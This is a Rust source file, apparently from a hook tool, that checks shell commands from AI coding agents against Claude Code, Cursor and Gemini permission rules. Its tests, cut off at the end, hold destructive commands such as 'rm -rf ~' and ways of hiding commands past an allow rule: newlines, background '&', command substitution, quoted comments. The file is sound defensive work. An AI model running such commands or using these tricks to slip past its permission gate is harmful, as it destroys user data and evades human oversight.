use super::constants::{CLAUDE_DIR, CURSOR_DIR, GEMINI_DIR, SETTINGS_JSON, SETTINGS_LOCAL_JSON};
use crate::core::bounded_read::{read_text, Links};
use crate::core::stream::exec_capture;
use crate::discover::lexer::{canonicalize_segment, split_for_permissions, CanonicalSegment};
use crate::discover::registry::route_for_rules;
use serde_json::Value;
use std::path::PathBuf;

/// Verdict from checking a command against Claude Code's permission rules.
#[derive(Debug, PartialEq, Eq, Clone)]
pub enum PermissionVerdict {
    /// An explicit allow rule matched — safe to auto-allow.
    Allow,
    /// A deny rule matched — pass through to Claude Code's native deny handling.
    Deny,
    /// An ask rule matched — rewrite the command but let Claude Code prompt the user.
    Ask,
    /// The command cannot be evaluated against configured rules; ask about the original input.
    Confirm,
    /// No rule matched — default to ask (matches Claude Code's least-privilege default).
    Default,
}

/// Check `cmd` against Claude Code's deny/ask/allow permission rules.
///
/// Precedence: Deny > Ask > Allow > Default (ask).
/// Returns `Default` when no rules match — callers should treat this as ask
/// to match Claude Code's least-privilege default.
pub fn check_command(cmd: &str) -> PermissionVerdict {
    check_command_for(cmd, Host::Claude)
}

/// The agent host whose own permission settings should be consulted.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Host {
    Claude,
    Cursor,
    Gemini,
}

pub fn check_command_for(cmd: &str, host: Host) -> PermissionVerdict {
    let (deny_rules, ask_rules, allow_rules) = match host {
        Host::Claude => load_permission_rules(),
        Host::Cursor => load_cursor_rules(),
        Host::Gemini => load_gemini_rules(),
    };
    // Claude Code reads `Bash(git push)` as exactly `git push`; Cursor's and
    // Gemini's rules without a wildcard are prefixes.
    let allow_match = match host {
        Host::Claude => AllowMatch::Exact,
        Host::Cursor | Host::Gemini => AllowMatch::Prefix,
    };
    // The rewriter looks past the user's transparent prefixes, so the rules
    // must see past them too.
    let transparent_prefixes = crate::core::config::Config::load()
        .map(|c| c.hooks.transparent_prefixes)
        .unwrap_or_default();
    check_command_with_rules_matching(
        cmd,
        &deny_rules,
        &ask_rules,
        &allow_rules,
        allow_match,
        &transparent_prefixes,
    )
}

/// Whether a deny rule matches `cmd` only once bdo looks past a wrapper or
/// prefix (`bdo proxy git push`, `timeout 5 git push`), and not as written.
/// The host matches its rules against the command as written, so it would
/// not apply that rule: the hook has to say `deny` itself.
pub fn deny_hidden_from_host(cmd: &str, host: Host) -> bool {
    let (deny_rules, _, _) = match host {
        Host::Claude => load_permission_rules(),
        Host::Cursor => load_cursor_rules(),
        Host::Gemini => load_gemini_rules(),
    };
    !deny_matches_as_written(cmd, &deny_rules)
}

/// Whether a deny rule matches a segment of `cmd` as written, quoting aside.
pub(crate) fn deny_matches_as_written(cmd: &str, deny_rules: &[String]) -> bool {
    let cmd = &*crate::discover::lexer::remove_line_continuations(cmd);
    split_compound_command(cmd).iter().any(|segment| {
        let canonical = canonicalize_segment(segment);
        deny_rules.iter().any(|pattern| {
            command_matches_pattern(segment, pattern)
                || command_matches_pattern(&canonical.text, pattern)
        })
    })
}

/// How an allow rule without a wildcard matches.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum AllowMatch {
    /// `git push` allows `git push` only.
    Exact,
    /// `git push` allows `git push` and `git push origin main`.
    Prefix,
}

/// Internal implementation allowing tests to inject rules without file I/O.
#[cfg(test)]
pub(crate) fn check_command_with_rules(
    cmd: &str,
    deny_rules: &[String],
    ask_rules: &[String],
    allow_rules: &[String],
) -> PermissionVerdict {
    check_command_with_rules_matching(
        cmd,
        deny_rules,
        ask_rules,
        allow_rules,
        AllowMatch::Prefix,
        &[],
    )
}

/// Deny and ask rules without a wildcard always match as prefixes: reading
/// them wider than the host does only adds a prompt.
pub(crate) fn check_command_with_rules_matching(
    cmd: &str,
    deny_rules: &[String],
    ask_rules: &[String],
    allow_rules: &[String],
    allow_match: AllowMatch,
    transparent_prefixes: &[String],
) -> PermissionVerdict {
    // Judge what bash will run: `--for\<newline>ce` is `--force`.
    let cmd = &*crate::discover::lexer::remove_line_continuations(cmd);
    let segments = split_compound_command(cmd);

    // Deny and ask rules are about what runs, so they also see each segment as
    // the shell will read it: `"--force"`, `--fo''rce`, `push  --force`.
    let canonical: Vec<CanonicalSegment> =
        segments.iter().map(|s| canonicalize_segment(s)).collect();
    // `FOO=1 git push`, `command git push` and `git -C . push` run `git push`,
    // and the rewriter routes them as `git push`, so deny and ask rules judge
    // that command too.
    let routes: Vec<_> = segments
        .iter()
        .map(|s| route_for_rules(s, transparent_prefixes))
        .collect();
    let routed: Vec<String> = routes.iter().map(|r| r.text.clone()).collect();
    // An opaque segment cannot be authorized against configured rules. With
    // no rules to apply, leave the original decision to the host as usual.
    let hides_a_command =
        (!deny_rules.is_empty() || !ask_rules.is_empty() || !allow_rules.is_empty())
            && routes.iter().any(|r| r.opaque);
    let inner: Vec<CanonicalSegment> = routed.iter().map(|s| canonicalize_segment(s)).collect();
    let restricted_by = |i: usize, rules: &[String]| {
        rules.iter().any(|pattern| {
            command_matches_pattern(&segments[i], pattern)
                || command_matches_pattern(&canonical[i].text, pattern)
                || command_matches_pattern(&routed[i], pattern)
                || command_matches_pattern(&inner[i].text, pattern)
        })
    };

    // Deny takes highest priority and pre-empts every other construct.
    for i in 0..segments.len() {
        if restricted_by(i, deny_rules) {
            return PermissionVerdict::Deny;
        }
    }
    if hides_a_command {
        return PermissionVerdict::Confirm;
    }

    // Can't decompose substitution / file-target redirects — never auto-allow.
    if crate::discover::lexer::contains_unattestable_construct(cmd) {
        return PermissionVerdict::Ask;
    }

    let mut any_ask = false;
    // Every non-empty segment must independently match an allow rule for the
    // compound command to receive Allow. See issue #1213: previously a single
    // matching segment escalated the entire chain to Allow, enabling bypass.
    let mut all_segments_allowed = true;
    let mut saw_segment = false;

    for (i, ((segment, canon), inner)) in segments.iter().zip(&canonical).zip(&inner).enumerate() {
        if segment.is_empty() {
            continue;
        }
        saw_segment = true;

        // Ask — if any segment matches an ask rule, the final verdict is Ask.
        if !any_ask && restricted_by(i, ask_rules) {
            any_ask = true;
        }

        // An expansion's value is unknown until it runs: `git push $X`,
        // `git push {--force,}`. If a deny or ask rule concerns this command,
        // it cannot be ruled out, so a person decides.
        if (canon.has_expansion || inner.has_expansion)
            && deny_rules.iter().chain(ask_rules).any(|rule| {
                rule_concerns_command(rule, canon) || rule_concerns_command(rule, inner)
            })
        {
            any_ask = true;
        }

        // Allow — every non-empty segment must match an allow rule independently.
        // As soon as one segment fails to match, the entire chain loses Allow status.
        if all_segments_allowed {
            let matched = allow_rules.iter().any(|pattern| {
                if allow_match == AllowMatch::Exact && !pattern.contains('*') {
                    segment == pattern
                } else {
                    command_matches_pattern(segment, pattern)
                }
            });
            if !matched {
                all_segments_allowed = false;
            }
        }
    }

    // Precedence: Deny > Ask > Allow > Default (ask).
    // Allow requires (1) at least one segment seen, (2) all segments matched, (3) non-empty rules.
    if any_ask {
        PermissionVerdict::Ask
    } else if saw_segment && all_segments_allowed && !allow_rules.is_empty() {
        PermissionVerdict::Allow
    } else {
        PermissionVerdict::Default
    }
}

/// Whether `rule` is about the same program as `canon`: its first literal word
/// matches, it starts with a wildcard, or the command name is itself unknown.
fn rule_concerns_command(rule: &str, canon: &CanonicalSegment) -> bool {
    let first = rule.split([' ', ':', '*']).next().unwrap_or_default();
    first.is_empty()
        || first == canon.first_word
        || canon.first_word.contains(['$', '*', '?', '[', '{', '`'])
}

/// Load deny, ask, and allow Bash rules from all Claude Code settings files.
///
/// Files read (in order, later files do not override earlier ones — all are merged):
/// 1. `$PROJECT_ROOT/.claude/settings.json`
/// 2. `$PROJECT_ROOT/.claude/settings.local.json`
/// 3. `~/.claude/settings.json`
/// 4. `~/.claude/settings.local.json`
///
/// Missing files are skipped. A file that exists but cannot be used (malformed
/// JSON, a FIFO or device, over 1 MiB) may hold deny or ask rules bdo cannot
/// see, so then no allow rule counts: the verdict is never `Allow`, and the
/// hook defers to the host, which applies its own settings.
fn load_permission_rules() -> (Vec<String>, Vec<String>, Vec<String>) {
    let mut deny_rules = Vec::new();
    let mut ask_rules = Vec::new();
    let mut allow_rules = Vec::new();
    let mut unusable = false;

    for path in get_settings_paths() {
        let json = match read_settings(&path) {
            Ok(Some(json)) => json,
            Ok(None) => continue,
            Err(()) => {
                unusable = true;
                continue;
            }
        };
        let Some(permissions) = json.get("permissions") else {
            continue;
        };

        append_bash_rules(permissions.get("deny"), &mut deny_rules);
        append_bash_rules(permissions.get("ask"), &mut ask_rules);
        append_bash_rules(permissions.get("allow"), &mut allow_rules);
    }

    if unusable {
        allow_rules.clear();
    }
    (deny_rules, ask_rules, allow_rules)
}

/// Extract Bash-scoped patterns from a JSON array and append them to `target`.
///
/// Only `Bash(...)` rules and a bare `Bash`, which covers every command, are
/// kept. Non-Bash rules (e.g. `Read(...)`) are ignored.
fn append_bash_rules(rules_value: Option<&Value>, target: &mut Vec<String>) {
    let Some(arr) = rules_value.and_then(|v| v.as_array()) else {
        return;
    };
    for rule in arr {
        if let Some(s) = rule.as_str() {
            if s == "Bash" {
                target.push("*".to_string());
            } else if s.starts_with("Bash(") {
                target.push(extract_bash_pattern(s).to_string());
            }
        }
    }
}

/// Return the ordered list of Claude Code settings file paths to check.
fn get_settings_paths() -> Vec<PathBuf> {
    let mut paths = Vec::new();

    if let Some(root) = claude_project_dir().or_else(find_project_root) {
        paths.push(root.join(CLAUDE_DIR).join(SETTINGS_JSON));
        paths.push(root.join(CLAUDE_DIR).join(SETTINGS_LOCAL_JSON));
    }
    if let Some(home) = dirs::home_dir() {
        paths.push(home.join(CLAUDE_DIR).join(SETTINGS_JSON));
        paths.push(home.join(CLAUDE_DIR).join(SETTINGS_LOCAL_JSON));
    }

    paths
}

// Only a confirmed absence can be ignored. Check the link itself so a
// dangling link is still a configured file, then follow valid links as usual.
fn read_settings(path: &std::path::Path) -> Result<Option<Value>, ()> {
    let unreadable = || {
        eprintln!(
            "[bdo] warning: cannot read permissions from {}",
            path.display()
        )
    };
    match std::fs::symlink_metadata(path) {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            // A dangling .claude or .gemini directory link also yields ENOENT.
            let dir = path.parent().ok_or_else(unreadable)?;
            match std::fs::symlink_metadata(dir) {
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
                Ok(meta) if meta.is_dir() || (meta.is_symlink() && dir.is_dir()) => {
                    return Ok(None)
                }
                _ => {
                    unreadable();
                    return Err(());
                }
            }
        }
        Err(_) => {
            unreadable();
            return Err(());
        }
        Ok(_) => {}
    }
    let content = read_text(path, Links::Follow).ok_or_else(unreadable)?;
    serde_json::from_str(&content).map(Some).map_err(|_| {
        eprintln!(
            "[bdo] warning: failed to parse permissions from {}",
            path.display()
        );
    })
}

fn append_wrapped_rules(rules_value: Option<&Value>, prefixes: &[&str], target: &mut Vec<String>) {
    let Some(arr) = rules_value.and_then(|v| v.as_array()) else {
        return;
    };
    for rule in arr.iter().filter_map(|r| r.as_str()) {
        for pre in prefixes {
            let bare = &pre[..pre.len() - 1];
            if rule == bare {
                target.push("*".to_string());
                break;
            }
            if let Some(inner) = rule.strip_prefix(pre).and_then(|s| s.strip_suffix(')')) {
                target.push(inner.to_string());
                break;
            }
        }
    }
}

// Global config only. Bushido auto-allows only the globally-trusted subset; anything
// else defers to the host, which applies its own project config and folder-trust.
// This keeps Bushido's allow set a subset of the host's — never more permissive.
fn global_config(dir: &str, file: &str) -> Result<Option<Value>, ()> {
    read_settings(&dirs::home_dir().ok_or(())?.join(dir).join(file))
}

fn load_cursor_rules() -> (Vec<String>, Vec<String>, Vec<String>) {
    let mut deny = Vec::new();
    let mut allow = Vec::new();
    if let Some(perms) = global_config(CURSOR_DIR, "cli-config.json")
        .ok()
        .flatten()
        .as_ref()
        .and_then(|j| j.get("permissions"))
    {
        append_wrapped_rules(perms.get("deny"), &["Shell("], &mut deny);
        append_wrapped_rules(perms.get("allow"), &["Shell("], &mut allow);
    }
    (deny, Vec::new(), allow)
}

// Gemini honors project `.gemini/settings.json` when the folder is trusted.
// folderTrust is off by default (folder trusted); when on, a folder is trusted
// only via GEMINI_CLI_TRUST_WORKSPACE here (dialog-only trust is treated as
// untrusted → global, which is safe: never more permissive than the host).
///
/// The second value disables allows if settings or folder trust are uncertain.
fn gemini_settings() -> (Option<Value>, bool) {
    let Ok(global) = global_config(GEMINI_DIR, SETTINGS_JSON) else {
        // Unknown folder trust must not enable project permissions.
        return (None, true);
    };
    let trusted = std::env::var("GEMINI_CLI_TRUST_WORKSPACE").as_deref() == Ok("true")
        || !global
            .as_ref()
            .and_then(|j| {
                j.pointer("/security/folderTrust/enabled")
                    .and_then(Value::as_bool)
            })
            .unwrap_or(false);
    if !trusted {
        return (global, false);
    }
    // Gemini workspaces need neither .claude nor Git. Do not mistake the
    // user's global settings for project settings or cross a repository root.
    let Ok(cwd) = std::env::current_dir() else {
        return (global, true);
    };
    // `cwd` is a resolved path; HOME may name the home directory through a link.
    let home = dirs::home_dir().map(|h| std::fs::canonicalize(&h).unwrap_or(h));
    for dir in cwd.ancestors() {
        if Some(dir) == home.as_deref() || dir.parent().is_none() {
            break;
        }
        let repo_root = match dir.join(".git").try_exists() {
            Ok(found) => found,
            Err(_) => return (global, true),
        };
        match read_settings(&dir.join(GEMINI_DIR).join(SETTINGS_JSON)) {
            // An ancestor outside a known workspace may restrict access,
            // but must not grant new permissions on its own.
            Ok(Some(v)) => return (Some(v), dir != cwd && !repo_root),
            Err(()) => return (global, true),
            Ok(None) if repo_root => break,
            Ok(None) => {}
        }
    }
    (global, false)
}

fn load_gemini_rules() -> (Vec<String>, Vec<String>, Vec<String>) {
    let mut deny = Vec::new();
    let mut ask = Vec::new();
    let mut allow = Vec::new();
    let shells = ["run_shell_command(", "ShellTool("];
    let (settings, unusable) = gemini_settings();
    // The hook's rewrite puts `BDO_AGENT=gemini bdo` in front of the command, which
    // the host's blocklist would no longer match, so bdo has to apply it itself.
    append_wrapped_rules(
        settings.as_ref().and_then(|j| j.get("excludeTools")),
        &shells,
        &mut deny,
    );
    if let Some(tools) = settings.as_ref().and_then(|j| j.get("tools")) {
        append_wrapped_rules(tools.get("exclude"), &shells, &mut deny);
        append_wrapped_rules(tools.get("allowed"), &shells, &mut allow);
        append_wrapped_rules(tools.get("confirmationRequired"), &shells, &mut ask);
    }
    if unusable {
        allow.clear();
    }
    (deny, ask, allow)
}

/// The project directory Claude Code started in, which it passes to hooks.
/// Its settings are the ones Claude Code applies; a `.claude/` nearer to the
/// working directory (a vendored package, a nested repository) is not.
fn claude_project_dir() -> Option<PathBuf> {
    let dir = PathBuf::from(std::env::var_os("CLAUDE_PROJECT_DIR")?);
    (dir.is_absolute() && dir.is_dir()).then_some(dir)
}

/// Locate the project root by walking up from CWD looking for `.claude/`.
///
/// Falls back to `git rev-parse --show-toplevel` if not found via directory walk.
fn find_project_root() -> Option<PathBuf> {
    // Fast path: walk up CWD looking for .claude/ — no subprocess needed.
    let mut dir = std::env::current_dir().ok()?;
    loop {
        if dir.join(CLAUDE_DIR).exists() {
            return Some(dir);
        }
        if !dir.pop() {
            break;
        }
    }

    // Fallback: git (spawns a subprocess, slower but handles monorepo layouts).
    let mut cmd = std::process::Command::new("git");
    cmd.args(["rev-parse", "--show-toplevel"]);
    let result = exec_capture(&mut cmd).ok()?;

    if result.success() {
        return Some(PathBuf::from(result.stdout.trim()));
    }

    None
}

/// Extract the pattern string from inside `Bash(pattern)`.
///
/// Returns the original string unchanged if it does not match the expected format.
pub(crate) fn extract_bash_pattern(rule: &str) -> &str {
    if let Some(inner) = rule.strip_prefix("Bash(") {
        if let Some(pattern) = inner.strip_suffix(')') {
            return pattern;
        }
    }
    rule
}

/// Check if `cmd` matches a Claude Code permission pattern.
///
/// Pattern forms:
/// - `*` → matches everything
/// - `prefix:*` or `prefix *` (trailing `*`, no other wildcards) → prefix match with word boundary
/// - `* suffix`, `pre * suf` → glob matching where `*` matches any sequence of characters
/// - `pattern` → exact match or prefix match (cmd must equal pattern or start with `{pattern} `)
pub(crate) fn command_matches_pattern(cmd: &str, pattern: &str) -> bool {
    // 1. Global wildcard
    if pattern == "*" {
        return true;
    }

    // 2. Trailing-only wildcard: fast path with word-boundary preservation
    //    Handles: "git push*", "git push *", "sudo:*"
    if let Some(p) = pattern.strip_suffix('*') {
        let prefix = p.trim_end_matches(':').trim_end();
        // Bug 2 fix: after stripping, if prefix is empty or just wildcards, match everything
        if prefix.is_empty() || prefix == "*" {
            return true;
        }
        // No other wildcards in prefix -> use word-boundary fast path
        if !prefix.contains('*') {
            return cmd == prefix || cmd.starts_with(&format!("{} ", prefix));
        }
        // Prefix still contains '*' -> fall through to glob matching
    }

    // 3. Complex wildcards (leading, middle, multiple): glob matching
    if pattern.contains('*') {
        return glob_matches(cmd, pattern);
    }

    // 4. No wildcard: exact match or prefix with word boundary
    cmd == pattern || cmd.starts_with(&format!("{} ", pattern))
}

/// Glob-style matching where `*` matches any character sequence (including empty).
///
/// Colon syntax normalized: `sudo:*` treated as `sudo *` for word separation.
fn glob_matches(cmd: &str, pattern: &str) -> bool {
    // Normalize colon-wildcard syntax: "sudo:*" -> "sudo *", "*:rm" -> "* rm"
    let normalized = pattern.replace(":*", " *").replace("*:", "* ");
    let parts: Vec<&str> = normalized.split('*').collect();

    // All-stars pattern (e.g. "***") matches everything
    if parts.iter().all(|p| p.is_empty()) {
        return true;
    }

    let mut search_from = 0;

    for (i, part) in parts.iter().enumerate() {
        if part.is_empty() {
            continue;
        }

        if i == 0 {
            // First segment: must be prefix (pattern doesn't start with *)
            if !cmd.starts_with(part) {
                return false;
            }
            search_from = part.len();
        } else if i == parts.len() - 1 {
            // Last segment: must be suffix (pattern doesn't end with *)
            if !cmd[search_from..].ends_with(*part) {
                return false;
            }
        } else {
            // Middle segment: find next occurrence.
            // Also accept end-of-string when the segment ends with whitespace — this
            // handles commands that terminate at the middle token without trailing args,
            // e.g. "git -C * diff:*" should match bare "git -C /path diff" (#1105).
            let remaining = &cmd[search_from..];
            if let Some(pos) = remaining.find(*part) {
                search_from += pos + part.len();
            } else {
                let trimmed = part.trim_end();
                if !trimmed.is_empty() && remaining.ends_with(trimmed) {
                    search_from += remaining.len();
                } else {
                    return false;
                }
            }
        }
    }

    true
}

fn split_compound_command(cmd: &str) -> Vec<String> {
    split_for_permissions(cmd)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_parse_bash_pattern() {
        assert_eq!(
            extract_bash_pattern("Bash(git push --force)"),
            "git push --force"
        );
        assert_eq!(extract_bash_pattern("Bash(*)"), "*");
        assert_eq!(extract_bash_pattern("Bash(sudo:*)"), "sudo:*");
        assert_eq!(extract_bash_pattern("Read(**/.env*)"), "Read(**/.env*)"); // unchanged
    }

    #[test]
    fn test_exact_match() {
        assert!(command_matches_pattern(
            "git push --force",
            "git push --force"
        ));
    }

    #[test]
    fn test_wildcard_colon() {
        assert!(command_matches_pattern("sudo rm -rf /", "sudo:*"));
    }

    #[test]
    fn test_no_match() {
        assert!(!command_matches_pattern("git status", "git push --force"));
    }

    #[test]
    fn test_deny_precedence_over_ask() {
        let deny = vec!["git push --force".to_string()];
        let ask = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force", &deny, &ask, &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_non_bash_rules_ignored() {
        assert_eq!(extract_bash_pattern("Read(**/.env*)"), "Read(**/.env*)");

        // With empty rule sets, verdict is Default (not Allow).
        assert_eq!(
            check_command_with_rules("cat .env", &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_empty_permissions() {
        // No rules at all → Default (ask), not Allow.
        assert_eq!(
            check_command_with_rules("git push --force", &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_prefix_match() {
        assert!(command_matches_pattern(
            "git push --force origin main",
            "git push --force"
        ));
    }

    #[test]
    fn test_wildcard_all() {
        assert!(command_matches_pattern("anything at all", "*"));
        assert!(command_matches_pattern("", "*"));
    }

    #[test]
    fn test_no_partial_word_match() {
        // "git push --forceful" must NOT match pattern "git push --force".
        assert!(!command_matches_pattern(
            "git push --forceful",
            "git push --force"
        ));
    }

    #[test]
    fn test_compound_command_deny() {
        let deny = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push --force", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_compound_command_ask() {
        let ask = vec!["git push".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push origin main", &[], &ask, &[]),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_compound_command_deny_overrides_ask() {
        let deny = vec!["git push --force".to_string()];
        let ask = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push --force", &deny, &ask, &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_quoted_operators_not_split() {
        // "&&" inside quotes must NOT cause a split — old naive splitter got this wrong
        let deny = vec!["git push --force".to_string()];
        assert_eq!(
            check_command_with_rules(r#"echo "git push --force && danger""#, &deny, &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_pipe_segments_checked() {
        let deny = vec!["rm -rf".to_string()];
        assert_eq!(
            check_command_with_rules("cat file | rm -rf /", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_ask_verdict() {
        let ask = vec!["git push".to_string()];
        assert_eq!(
            check_command_with_rules("git push origin main", &[], &ask, &[]),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_sudo_wildcard_no_false_positive() {
        // "sudoedit" must NOT match "sudo:*" (word boundary respected).
        assert!(!command_matches_pattern("sudoedit /etc/hosts", "sudo:*"));
    }

    // Bug 2: *:* catch-all must match everything
    #[test]
    fn test_star_colon_star_matches_everything() {
        assert!(command_matches_pattern("rm -rf /", "*:*"));
        assert!(command_matches_pattern("git push --force", "*:*"));
        assert!(command_matches_pattern("anything", "*:*"));
    }

    // Bug 3: leading wildcard — positive
    #[test]
    fn test_leading_wildcard() {
        assert!(command_matches_pattern("git push --force", "* --force"));
        assert!(command_matches_pattern("npm run --force", "* --force"));
    }

    // Bug 3: leading wildcard — negative (suffix anchoring)
    #[test]
    fn test_leading_wildcard_no_partial() {
        assert!(!command_matches_pattern("git push --forceful", "* --force"));
        assert!(!command_matches_pattern("git push", "* --force"));
    }

    // Bug 3: middle wildcard — positive
    #[test]
    fn test_middle_wildcard() {
        assert!(command_matches_pattern("git push main", "git * main"));
        assert!(command_matches_pattern("git rebase main", "git * main"));
    }

    // Bug 3: middle wildcard — negative
    #[test]
    fn test_middle_wildcard_no_match() {
        assert!(!command_matches_pattern("git push develop", "git * main"));
    }

    // Bug 3: middle wildcard at end-of-command (no trailing args) — #1105
    #[test]
    fn test_middle_wildcard_at_end_of_command() {
        // "git -C * diff:*" should match bare "git -C /path diff" (no trailing flags)
        assert!(command_matches_pattern(
            "git -C /path diff",
            "git -C * diff:*"
        ));
        // Must still match when there ARE trailing args
        assert!(command_matches_pattern(
            "git -C /path diff --stat",
            "git -C * diff:*"
        ));
        // Must NOT match a different subcommand
        assert!(!command_matches_pattern(
            "git -C /path status",
            "git -C * diff:*"
        ));
    }

    // Bug 3: multiple wildcards
    #[test]
    fn test_multiple_wildcards() {
        assert!(command_matches_pattern(
            "git push --force origin main",
            "git * --force *"
        ));
        assert!(!command_matches_pattern(
            "git pull origin main",
            "git * --force *"
        ));
    }

    // Integration: deny with leading wildcard
    #[test]
    fn test_deny_with_leading_wildcard() {
        let deny = vec!["* --force".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
        assert_eq!(
            check_command_with_rules("git push", &deny, &[], &[]),
            PermissionVerdict::Default
        );
    }

    // Integration: deny *:* blocks everything
    #[test]
    fn test_deny_star_colon_star() {
        let deny = vec!["*:*".to_string()];
        assert_eq!(
            check_command_with_rules("rm -rf /", &deny, &[], &[]),
            PermissionVerdict::Deny
        );
    }

    // --- Allow rules tests ---

    #[test]
    fn test_explicit_allow_rule() {
        let allow = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_allow_wildcard() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git log --oneline", &[], &[], &allow),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_deny_overrides_allow() {
        let deny = vec!["git push --force".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git push --force", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_ask_overrides_allow() {
        let ask = vec!["git push".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git push origin main", &[], &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    #[test]
    fn test_no_rules_returns_default() {
        assert_eq!(
            check_command_with_rules("cargo test", &[], &[], &[]),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_default_not_allow_when_unmatched() {
        // Commands not in any list should get Default, not Allow
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("cargo build", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    // --- Regression tests for #1213 ---
    // Compound command permission escalation: a single allowed segment must NOT
    // grant Allow to the entire chain. Every non-empty segment must match
    // independently.

    #[test]
    fn test_compound_allow_requires_every_segment() {
        // Reproduces #1213: `git status` is allowed but `git add .` is not.
        // Previously the chain was escalated to Allow — must now demote to Default.
        let allow = vec![
            "git status *".to_string(),
            "git status".to_string(),
            "cargo *".to_string(),
        ];

        // Single allowed command → Allow
        assert_eq!(
            check_command_with_rules("git status", &[], &[], &allow),
            PermissionVerdict::Allow
        );

        // Single unallowed command → Default
        assert_eq!(
            check_command_with_rules("git add .", &[], &[], &allow),
            PermissionVerdict::Default
        );

        // BUG #1213: chain with one allowed + one unallowed → must be Default
        assert_eq!(
            check_command_with_rules("git status && git add .", &[], &[], &allow),
            PermissionVerdict::Default,
            "allowed segment must not escalate unallowed segment"
        );

        // Three-segment chain with middle unallowed → Default
        assert_eq!(
            check_command_with_rules(
                "cargo test && git add . && git commit -m foo",
                &[],
                &[],
                &allow,
            ),
            PermissionVerdict::Default,
            "middle unallowed segment must demote the whole chain"
        );

        // Unallowed-then-allowed ordering must also demote
        assert_eq!(
            check_command_with_rules("git add . && git status", &[], &[], &allow),
            PermissionVerdict::Default,
            "unallowed first segment must demote the chain"
        );
    }

    #[test]
    fn test_compound_allow_all_segments_matched() {
        // All segments match → Allow (regression: wildcard allow still works)
        let allow = vec!["git *".to_string(), "cargo *".to_string()];

        assert_eq!(
            check_command_with_rules("git status && cargo test", &[], &[], &allow),
            PermissionVerdict::Allow
        );

        assert_eq!(
            check_command_with_rules(
                "git log --oneline && cargo build && git status",
                &[],
                &[],
                &allow
            ),
            PermissionVerdict::Allow
        );
    }

    #[test]
    fn test_compound_allow_semicolon_separator() {
        // `;` separator must be handled identically to `&&`.
        let allow = vec!["git status".to_string()];
        assert_eq!(
            check_command_with_rules("git status; git push", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_compound_allow_pipe_separator() {
        // `|` separator must be handled identically to `&&`.
        let allow = vec!["git log".to_string()];
        assert_eq!(
            check_command_with_rules("git log | grep foo", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_compound_allow_or_separator() {
        // `||` separator must also split segments.
        let allow = vec!["cargo build".to_string()];
        assert_eq!(
            check_command_with_rules("cargo build || cargo clean", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_compound_ask_still_wins_over_partial_allow() {
        // If any segment hits an ask rule, verdict is Ask (ask > allow).
        let ask = vec!["git push".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status && git push origin main", &[], &ask, &allow),
            PermissionVerdict::Ask
        );
    }

    // --- Permission-gate bypass hardening -----------------------------------

    #[test]
    fn test_newline_hidden_command_denied() {
        let deny = vec!["rm:*".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status\nrm -rf ~", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_newline_hidden_command_not_auto_allowed() {
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status\nrm -rf ~", &[], &[], &allow),
            PermissionVerdict::Default
        );
    }

    #[test]
    fn test_background_hidden_command_denied() {
        let deny = vec!["rm:*".to_string()];
        let allow = vec!["git *".to_string()];
        assert_eq!(
            check_command_with_rules("git status & rm -rf ~", &deny, &[], &allow),
            PermissionVerdict::Deny
        );
    }

    #[test]
    fn test_line_continued_substitution_never_auto_allowed() {
        // Allowed command pairs must not combine through `$\<newline>(`:
        // `git log $(echo --output=/path)` writes a file.
        let allow = vec![
            "git *".to_string(),
            "printf *".to_string(),
            "echo *".to_string(),
        ];
        for cmd in [
            "git status $(printf X)",
            "git status $\\\n(printf X)",
            "git log $\\\n(echo --output=/tmp/x)",
            "git log \"$\\\n(echo --output=/tmp/x)\"",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Ask,
                "{cmd:?}"
            );
        }
    }

    #[test]
    fn test_comment_quote_cannot_hide_the_next_line() {
        let allow = vec!["git status".to_string()];
        for cmd in [
            "git status # it's\nrm -rf important '",
            "git status # it\"s\nrm -rf important \"",
        ] {
            assert_eq!(
                check_command_with_rules(cmd, &[], &[], &allow),
                PermissionVerdict::Default,
                "{cmd:?}"
            );
        }
        assert_eq!(
            check_command_with_rules("git status # just a note", &[], &[], &allow),
